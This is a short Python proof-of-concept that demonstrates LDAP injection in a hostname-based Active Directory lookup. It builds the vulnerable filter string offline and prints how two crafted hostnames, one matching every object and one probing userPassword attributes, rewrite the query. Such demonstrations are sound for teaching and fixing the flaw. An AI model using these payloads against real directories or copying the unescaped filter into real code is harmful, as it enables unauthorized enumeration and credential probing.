#!/usr/bin/env python3
# =============================================================
#  PoC: LDAP injection in check_computer_exists_in_ad().
#
#  This demo shows how the filter is rewritten by a crafted
#  hostname. It builds the filter string only (no live AD
#  connection needed) to make the injection obvious.
# =============================================================

def build_filter(hostname):
    # Reproduces the vulnerable logic
    return f"(cn={hostname})"


for hostname in ["workstation01", "*)(uid=*", "*)(|(uid=*)(userPassword=*)"]:
    f = build_filter(hostname)
    print(f"hostname={hostname!r}")
    print(f"  -> filter: {f}")
    if any(c in hostname for c in "*()|"):
        print("  -> INJECTION: filter structure changed by attacker input")
    print()

# (cn=*)(uid=*) returns every object; the second payload probes attributes.
